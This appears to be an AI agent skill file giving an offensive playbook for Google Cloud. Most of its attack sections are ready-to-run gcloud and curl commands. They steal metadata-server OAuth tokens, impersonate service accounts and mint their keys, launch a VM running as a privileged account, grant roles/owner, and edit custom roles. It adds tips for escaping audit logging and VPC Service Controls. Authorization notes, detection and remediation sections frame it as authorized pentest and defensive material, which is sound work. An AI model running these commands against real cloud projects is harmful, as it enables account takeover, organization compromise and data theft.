---
name: godmode-gcp
description: "Google Cloud Platform offensive testing for authorized cloud red-team and pentest engagements: service-account enumeration and impersonation (iam.serviceAccounts.getAccessToken / signJwt / signBlob, implicit delegation), the actAs (iam.serviceAccounts.actAs) PassRole-equivalent, metadata-server abuse via SSRF (compute instance OAuth tokens, required Metadata-Flavor header, scope limits), IAM privilege-escalation paths (Rhino/Praetorian catalogue), Cloud Storage and resource misconfig, and project-to-folder-to-organization pivots. Covers token minting, custom-role abuse, and GuardDuty/SCC-aware safe PoC. Load when a GCP project, service account key, gcloud session, or GCE SSRF is in scope and you need to enumerate, escalate, impersonate, or pivot."
version: "1.2.0"
last_verified: "2026-12-25"
category: cloud
surface: "Google Cloud Platform (GCP) project / IAM"
severity: critical
difficulty: advanced
triggers:
  - "gcp pentest"
  - "gcp privilege escalation"
  - "service account impersonation"
  - "iam serviceaccounts actas"
  - "getaccesstoken gcp"
  - "gcp metadata server"
  - "signjwt signblob"
  - "gcs bucket misconfig"
  - "gcp org pivot"
  - "compute metadata token"
tags:
  - cloud
  - gcp
  - iam
  - service-account
  - privilege-escalation
  - metadata
mitre:
  - T1552.005
  - T1078.004
  - T1098.001
  - T1580
  - T1134
cwe:
  - CWE-269
  - CWE-266
  - CWE-918
owasp:
  - "A10:2021"
  - "A01:2021"
capec:
  - CAPEC-664
  - CAPEC-122
  - CAPEC-233
tools:
  - gcloud
  - gcp-iam-privilege-escalation
  - scoutsuite
  - gcpbucketbrute
  - cloudfox
  - google-cloud-sdk
prerequisites:
  - godmode-rules-of-engagement
related:
  - godmode-cloud-privesc
  - godmode-aws
  - godmode-azure-entra
authorization: required
sources:
  - title: "Rhino Security Labs — Privilege Escalation in GCP (Part 1)"
    url: "https://rhinosecuritylabs.com/gcp/privilege-escalation-google-cloud-platform-part-1"
    kind: research
  - title: "Rhino Security Labs — GCP IAM privilege escalation (methods & tooling)"
    url: "https://rhinosecuritylabs.com/gcp/iam-privilege-escalation-gcp/"
    kind: research
  - title: "Praetorian — GCP service-account-based privilege escalation paths"
    url: "https://www.praetorian.com/blog/google-cloud-platform-gcp-service-account-based-privilege-escalation-paths/"
    kind: research
  - title: "Google Cloud — Service account impersonation docs"
    url: "https://cloud.google.com/iam/docs/service-account-impersonation"
    kind: docs
  - title: "HackTricks Cloud — GCP Pentesting"
    url: "https://cloud.hacktricks.xyz/pentesting-cloud/gcp-security"
    kind: research
  - title: "Mandiant (Google Cloud) — Cloud metadata abuse (UNC2903)"
    url: "https://cloud.google.com/blog/topics/threat-intelligence/cloud-metadata-abuse-unc2903"
    date: "2021-09"
    kind: research
  - title: "MITRE ATT&CK — Cloud Instance Metadata API (T1552.005)"
    url: "https://attack.mitre.org/techniques/T1552/005/"
    kind: standard
  - title: "Tenable — ConfusedComposer: privilege escalation in GCP Cloud Composer"
    url: "https://www.tenable.com/blog/confusedcomposer-a-privilege-escalation-vulnerability-impacting-gcp-composer"
    date: "2025-04"
    kind: research
  - title: "Tenable — ConfusedFunction: privilege escalation in GCP Cloud Functions"
    url: "https://www.tenable.com/blog/confusedfunction-a-privilege-escalation-vulnerability-impacting-gcp-cloud-functions"
    date: "2024"
    kind: research
  - title: "Tenable — ImageRunner: privilege escalation in GCP Cloud Run"
    url: "https://www.tenable.com/blog/imagerunner-a-privilege-escalation-vulnerability-impacting-gcp-cloud-run"
    date: "2025-01"
    kind: research
  - title: "Cisco Talos — Duping Cloud Functions: an emerging serverless attack vector"
    url: "https://blog.talosintelligence.com/duping-cloud-functions-an-emerging-serverless-attack-vector/"
    kind: research
---

# Google Cloud Platform — Offensive Testing Methodology

GCP's IAM model centers on **service accounts** (SAs): non-human identities that resources run as and that humans can *impersonate*. Compromise in GCP is almost always a chain of impersonations: you hold some identity, you find an SA you can mint a token for (directly or by acting as it), that SA has more rights, and you repeat — potentially climbing from a single project up through folders to the whole organization. The two permissions that matter most are `iam.serviceAccounts.getAccessToken` (mint a token *as* an SA) and `iam.serviceAccounts.actAs` (GCP's `PassRole` equivalent — attach an SA to a resource you create and inherit its identity). The metadata server on every GCE instance hands out the attached SA's OAuth token, making SSRF a direct credential source.

> **Authorization:** Enumeration and impersonation are logged in Cloud Audit Logs and may trigger Security Command Center findings; privilege escalation and persistence modify the project/org. Only test within written scope and an agreed project/org boundary, prefer read-only proofs, and remove anything you create. See `godmode-rules-of-engagement`.

## Quick Workflow

1. **Identify the active identity:** `gcloud auth list`, `gcloud config list` — user vs. SA, which project.
2. **Enumerate reachable permissions and SAs:** check what you actually hold with `testIamPermissions` (not `list-testable-permissions`, which only lists applicable permissions), SA list, who can impersonate what, custom roles.
3. **Map escalation edges:** token minting (`getAccessToken`/`signJwt`/`signBlob`/implicit delegation), `actAs` + resource create, `setIamPolicy`, custom-role edits.
4. **Impersonate / escalate** along the shortest edge to a higher-privileged SA.
5. **Pivot up the hierarchy:** project → folder → organization (org-level roles are the crown).
6. **Prove impact safely**, delete created keys/resources, report least-privilege fixes.

---

## Reconnaissance & Surface Mapping

```bash
# Who am I and where?
gcloud auth list                                   # active account (user or SA)
gcloud config list                                 # project, region
gcloud projects list                               # projects I can see
# What can THIS identity actually do on a resource? (the key question)
gcloud projects get-iam-policy <project>
gcloud iam service-accounts list --project <project>
# list-testable-permissions lists the permissions that CAN apply to a resource (all applicable),
# NOT the ones you hold. To learn what YOU can actually do, feed those into testIamPermissions.
gcloud iam list-testable-permissions //cloudresourcemanager.googleapis.com/projects/<project>
# What you actually hold (the real "can I?" oracle):
gcloud projects test-iam-permissions <project> --permissions=iam.serviceAccounts.actAs,resourcemanager.projects.setIamPolicy
# SA keys, custom roles, org structure
gcloud iam service-accounts keys list --iam-account <sa_email>
gcloud iam roles list --project <project>          # custom roles (often over-broad)
gcloud organizations list ; gcloud resource-manager folders list --organization <id>
```

If you have an **SSRF on a GCE instance** (not creds yet), go straight to the metadata server.

Decision tree:
- **Active identity is a user** → look for SAs you can impersonate (`getAccessToken`/`actAs`), and over-broad custom roles.
- **Active identity is an SA with a key** → enumerate its roles, then chain impersonation to higher SAs.
- **On a GCE instance** → read the metadata token; its power = SA roles ∩ instance scopes.
- **Org/folder-level role visible** → that's the top of the hierarchy; prioritize it.

---

## Detection & Triage

Cloud Audit Logs record Admin Activity (always on) and, if enabled, Data Access. Impersonation (`GenerateAccessToken`), key creation, and IAM policy changes are visible; Security Command Center has findings for suspicious token generation / implicit delegation. Triage with read-only `list`/`get`/`testIamPermissions` calls before anything that writes.

---

## Exploitation

### Metadata server abuse (GCE SSRF → SA token)

Every GCE instance exposes a metadata server at `169.254.169.254` / `metadata.google.internal`. It requires the header `Metadata-Flavor: Google` (so trivial header-less SSRF fails), and returns an OAuth token for the instance's attached SA. The token's power is capped by **both** the SA's IAM roles **and** the instance's OAuth *scopes* set at launch — a broadly-scoped SA on a `cloud-platform`-scoped instance is the jackpot.

```bash
# From on-host / full-request SSRF that can set a header:
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token"
# Also valuable:
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/scopes"
curl -s -H "Metadata-Flavor: Google" \
 "http://metadata.google.internal/computeMetadata/v1/instance/attributes/?recursive=true"   # startup scripts, often secrets
# Use the token:
curl -s -H "Authorization: Bearer <TOKEN>" \
 "https://cloudresourcemanager.googleapis.com/v1/projects/<project>:getIamPolicy" -X POST
```

SSRF that can only GET without custom headers is blocked by the `Metadata-Flavor` requirement (similar in spirit to AWS IMDSv2) — but many SSRF primitives *do* forward headers or allow them, so treat metadata as reachable until proven otherwise. Historically, metadata-token theft via SSRF drove real intrusions (Mandiant UNC2903).

### Service-account impersonation (the core privesc)

If your identity has token-minting permissions over a target SA, become it.

```bash
# Direct: mint an access token AS the target SA (needs roles/iam.serviceAccountTokenCreator or the perm)
gcloud auth print-access-token --impersonate-service-account=<target_sa_email>
# Or run any gcloud command as the SA:
gcloud <any-command> --impersonate-service-account=<target_sa_email>
# Mint a key for the target SA (persistent creds — gate this; prefer tokens)
gcloud iam service-accounts keys create key.json --iam-account=<target_sa_email>
```

Token-generation permissions, in order of usefulness:
- **`iam.serviceAccounts.getAccessToken`** → OAuth access token as the SA (direct impersonation).
- **`iam.serviceAccounts.signJwt`** → sign a JWT as the SA, exchange for a token (works even without `getAccessToken`).
- **`iam.serviceAccounts.signBlob`** → sign arbitrary blobs → forge tokens/assertions.
- **`iam.serviceAccounts.implicitDelegation`** → chain through an intermediate SA to a final SA's token.
- **`iam.serviceAccounts.getOpenIdToken`** → OIDC identity token for the SA.

### actAs + resource creation (PassRole-equivalent)

`iam.serviceAccounts.actAs` lets you *attach* an SA to a new resource you create; the resource then runs as that SA. Create a resource you can execute in, with a powerful SA attached, and inherit it.

```bash
# Example: create a GCE instance running AS a privileged SA, with a startup script you control
gcloud compute instances create pwn-vm \
  --service-account=<privileged_sa_email> \
  --scopes=cloud-platform \
  --metadata startup-script='#! /bin/bash
    curl -s -H "Metadata-Flavor: Google" \
      http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token'
# Same idea via Cloud Functions / Cloud Run / GKE / Dataproc / Cloud Build — any service that runs as an SA
```

Rhino Security Labs and Praetorian catalogue ~dozens of such paths; most require `actAs` **plus** a create/deploy permission on a compute-capable service. One without the other is a dead end — check for both.

### IAM policy & custom-role abuse

```bash
# If you can set IAM policy on a project/SA/resource, grant yourself (or a controlled SA) more:
gcloud projects add-iam-policy-binding <project> \
  --member="serviceAccount:<my_sa>" --role="roles/owner"       # needs resourcemanager.projects.setIamPolicy (GATE)
# Over-broad CUSTOM roles are a frequent find — a role you can edit (iam.roles.update) that's widely assigned
gcloud iam roles update <role> --project <project> --add-permissions=resourcemanager.projects.setIamPolicy
```

### Cloud Storage & other misconfig

```bash
# Public / misconfigured buckets
gsutil ls -r gs://<bucket>                                     # readable?
gsutil iam get gs://<bucket>                                   # allUsers / allAuthenticatedUsers bindings?
# Enumerate likely bucket names anonymously (RhinoSecurityLabs GCPBucketBrute)
python3 gcpbucketbrute.py -k <keyword> -u                       # unauthenticated check
```

Also check Secret Manager (`gcloud secrets versions access`), Cloud SQL, and GKE workload identity.

### Project → folder → organization pivots

GCP IAM is hierarchical: roles granted at the **org** or **folder** level are inherited by all projects beneath. The endgame is an org-level role (`roles/resourcemanager.organizationAdmin`, `roles/owner` at org). Enumerate org/folder IAM policies wherever visible; an SA with folder/org bindings is a far bigger prize than a project-local one.

---

## Command Arsenal

The commands above cover the common path. The **full, copy-paste arsenal** — identity/permission enumeration (incl. programmatic `testIamPermissions`), the complete metadata dance (token/scopes/identity/attributes), the full impersonation set (`getAccessToken`/`signJwt`/`signBlob`/`implicitDelegation`/`generateIdToken` via gcloud *and* the IAM Credentials REST API), the `actAs`+service matrix (GCE/Functions/Run/Dataproc/Composer/Cloud Build/Deployment Manager) with the named **ConfusedFunction/ConfusedComposer/ImageRunner/Eventarc** service-to-service paths, IAM/custom-role abuse, storage/secret looting, org pivots, persistence, and Workload Identity Federation — is in [`arsenal.md`](arsenal.md). Load it when you need the full set.

Permission-selection guide:
- **Can I impersonate?** Check `getAccessToken` → else `signJwt` → `signBlob` → `implicitDelegation`. Don't stop at the first denial.
- **Can I `actAs`?** Only useful paired with a create/deploy perm on a compute service — check both.
- **Where's the token weak?** Read `.../default/scopes`; `cloud-platform` means no cap.

## Bypass Playbook

Reaching the metadata server past the `Metadata-Flavor: Google` + XFF-reject requirement (header-forwarding gadgets, `v1beta1` legacy endpoint, alternate IP encodings), the scope-cap reality (`signJwt` sidesteps instance scopes), and Cloud-Audit-Log / SCC / **VPC Service Controls** / org-policy-aware operation are in [`bypasses.md`](bypasses.md).

Key operational facts while enumerating:
```text
Data Access audit logs are OFF by default (except BigQuery) -> list/get/testIamPermissions recon is often UNLOGGED.
Admin Activity logs are ALWAYS ON -> every write (SetIamPolicy, keys create, GenerateAccessToken) is visible.
VPC Service Controls can deny a valid token used from OUTSIDE the perimeter -> operate on the compromised workload.
```

---

## Current Techniques & Recent CVEs

| Date | Technique | Applies to | Notes / Source |
|---|---|---|---|
| 2026 | **Eventarc PE → Service Agent via Pipelines** (Tenable TRA-2026-15) | Eventarc Advanced / Pipelines | Service-to-service escalation to a service agent; verify the advisory before relying on specifics (Tenable) |
| 2025-04 | **ConfusedComposer** — Composer PyPI install reached a privileged SA via **Cloud Build's metadata** | Cloud Composer | Variant of ConfusedFunction; Google fixed it **Apr 13 2025** by dropping the Cloud Build SA for PyPI installs (Tenable TRA-2025-03) |
| 2025-01 | **ImageRunner** — point a Cloud Run service at an image its SA could pull, inheriting the SA | Cloud Run | Google now requires the **creating principal** to hold image-pull permission (rolled out **Jan 28 2025**) (Tenable) |
| 2024 | **ConfusedFunction** — deploying a Cloud Function spins up a Cloud Build instance with the **default Cloud Build SA**; abuse its broad perms | Cloud Functions | The emerging serverless-privesc class (Tenable TRA-2024-20; Talos) |
| ongoing | **SA impersonation chains** (`getAccessToken`/`signJwt`/`signBlob`/implicit delegation) | Over-granted token-creator roles | Mint tokens without a key; climb SA→SA; `signJwt` works when `getAccessToken` is denied (Rhino; Praetorian) |
| ongoing | **`actAs` + resource create** (GCE/Functions/Run/Dataproc/Composer/Cloud Build/Deployment Manager) | `actAs` plus a deploy permission | Inherit a privileged SA via a resource you run; `deploymentmanager.deployments.create` runs as the Google-APIs SA (Rhino) |
| ongoing | **Metadata token theft via SSRF** (`Metadata-Flavor` + scopes cap) | GCE workloads | Token power = SA roles ∩ instance scopes; `cloud-platform` scope removes the cap; historical UNC2903 abuse (Mandiant) |
| ongoing | **Workload Identity Federation loose attribute mapping** (GitHub/AWS/k8s → GCP SA) | WIF pools | GCP equivalent of a missing OIDC `sub`; keyless cross-cloud impersonation (see `godmode-cloud-privesc`) |
| ongoing | **Org/folder-inherited bindings** / **over-broad custom roles** (`iam.roles.update`) | Hierarchical IAM | Org-level SA bindings = org takeover; add `setIamPolicy` to a widely-assigned role (Rhino; HackTricks Cloud) |

Verify any CVE against the vendor advisory; the named Confused*/ImageRunner issues were fixed on the dates shown — most other GCP findings are IAM-misconfiguration-driven, not CVE-driven.

---

## Proving Impact (Safe PoC)

- Demonstrate impersonation by printing a token for the target SA and doing one benign read (`getIamPolicy`, list a non-sensitive bucket) — don't mint long-lived keys unless required, and delete them if you do.
- For `actAs`, create one clearly-named resource, capture the inherited token, then **delete the resource**.
- For IAM/custom-role edits, add a clearly-labeled temporary binding/permission, show the elevated call, then **remove it**.
- For metadata, show the token + scopes; redact the token in the report.
- Screenshot `gcloud auth list` / token scopes and the elevated action with timestamps. List and revert everything created.

---

## Detection / Defender View

- **Cloud Audit Logs:** `GenerateAccessToken` / `SignJwt` / `SignBlob` (impersonation); `CreateServiceAccountKey` (new SA keys — rare in healthy ops); `SetIamPolicy` additions; `roles.update`/`roles.create` on custom roles; `compute.instances.insert` with an attached SA + startup script; `functions`/`run`/`composer`/`dataproc`/`deploymentmanager` deploys with an attached SA. **Admin Activity is always on (writes are logged); Data Access is OFF by default — read-only recon is often unlogged.**
- **Service-to-service privesc tells:** Cloud Build jobs created by a Function/Composer deploy running as the default Cloud Build SA (ConfusedFunction/ConfusedComposer); Cloud Run create/update by a principal lacking image-pull rights (ImageRunner, pre-fix).
- **SCC / Event Threat Detection:** suspicious token generation, implicit delegation to a more-privileged account, anomalous IAM grants, added/leaked SA keys, public bucket exposure; VPC-SC perimeter violations.
- **Metadata theft tell:** an instance's SA token used from an IP/resource that isn't the instance.
- **Hunt:** new SA keys without change tickets; impersonation by principals that don't normally impersonate; org/folder IAM changes; `allUsers`/`allAuthenticatedUsers` bindings; custom-role permission additions; WIF token exchanges with unexpected external subjects.

## Remediation

- **Least privilege on SAs:** avoid `roles/owner`/`editor`; grant granular roles; never attach broadly-scoped SAs to internet-facing compute.
- **Lock down impersonation:** restrict `serviceAccountTokenCreator`/`serviceAccountUser`/`actAs`; audit who can impersonate whom.
- **Disable/limit SA keys:** prefer short-lived impersonation tokens and Workload Identity Federation over downloaded keys; use org policy `disableServiceAccountKeyCreation`.
- **Metadata/SSRF:** set restrictive instance OAuth scopes (don't default to `cloud-platform`), fix SSRF, disable legacy `v1beta1` metadata, and use Workload Identity on GKE instead of node SAs.
- **Service-to-service:** patch is upstream for ConfusedFunction/ConfusedComposer/ImageRunner — keep Cloud Build/Composer/Run current; grant the *deploying* principal only the minimal roles and never a broad default Cloud Build SA; scope `actAs` tightly.
- **Workload Identity Federation:** require exact attribute conditions (subject/repo/aud); no loose `attribute.*` mappings — the GCP analogue of a missing OIDC `sub`.
- **Custom roles:** review for over-broad permissions; restrict `iam.roles.update`/`create`.
- **Hierarchy hygiene:** minimize org/folder-level grants; use org policies (`disableServiceAccountKeyCreation`, domain-restricted sharing) and VPC-SC; enable Data Access logs + SCC Premium / Event Threat Detection.

## Engagement Cheatsheet

```bash
# 1. identity + project
gcloud auth list ; gcloud config list ; gcloud projects list
# 2. enumerate SAs + testable perms + custom roles
gcloud iam service-accounts list ; gcloud projects test-iam-permissions <p> --permissions=<perm1>,<perm2>   # what you actually hold
# 3. impersonate a higher SA
gcloud auth print-access-token --impersonate-service-account=<target_sa>
# 4. actAs escalation (create resource running as privileged SA) -> grab token -> delete resource
# 5. metadata token on GCE
curl -s -H "Metadata-Flavor: Google" http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
# 6. pivot up to folder/org; prove impact read-only; delete keys/resources; report least-priv fixes
```

## Pitfalls & OPSEC

- A metadata token is capped by instance **scopes** *and* SA roles — a powerful SA with narrow scopes may still be limited; check scopes.
- Creating SA **keys** is persistent and audited — prefer short-lived impersonation tokens; delete any key you must create.
- `actAs` alone does nothing — you also need a create/deploy permission on a compute service.
- `signJwt`/`signBlob` can yield tokens even when `getAccessToken` is denied — don't stop at the obvious permission.
- Impersonation and key creation are logged; in stealth engagements, chain deliberately rather than spraying impersonations.
- Org/folder bindings outrank project ones — don't tunnel-vision on a single project.

## Key References

- MITRE ATT&CK T1552.005 (cloud metadata), T1078.004 (cloud accounts), T1098.001 (additional cloud creds), T1134 (token manipulation); CWE-269/266/918; OWASP A10:2021 (SSRF), A01:2021; CAPEC-664/122/233.
- Rhino Security Labs — GCP privilege escalation — https://rhinosecuritylabs.com/gcp/privilege-escalation-google-cloud-platform-part-1 and https://rhinosecuritylabs.com/gcp/iam-privilege-escalation-gcp/
- Praetorian — GCP SA-based privesc paths — https://www.praetorian.com/blog/google-cloud-platform-gcp-service-account-based-privilege-escalation-paths/
- Google Cloud — Service account impersonation — https://cloud.google.com/iam/docs/service-account-impersonation
- Tenable — ConfusedComposer — https://www.tenable.com/blog/confusedcomposer-a-privilege-escalation-vulnerability-impacting-gcp-composer ; ConfusedFunction — https://www.tenable.com/blog/confusedfunction-a-privilege-escalation-vulnerability-impacting-gcp-cloud-functions ; ImageRunner — https://www.tenable.com/blog/imagerunner-a-privilege-escalation-vulnerability-impacting-gcp-cloud-run
- Cisco Talos — Duping Cloud Functions (serverless attack vector) — https://blog.talosintelligence.com/duping-cloud-functions-an-emerging-serverless-attack-vector/
- HackTricks Cloud — GCP — https://cloud.hacktricks.xyz/pentesting-cloud/gcp-security ; Mandiant UNC2903 — https://cloud.google.com/blog/topics/threat-intelligence/cloud-metadata-abuse-unc2903
- Companion files in this skill: [`arsenal.md`](arsenal.md) (full command/impersonation set), [`bypasses.md`](bypasses.md) (metadata reach + audit-log/SCC/VPC-SC evasion).
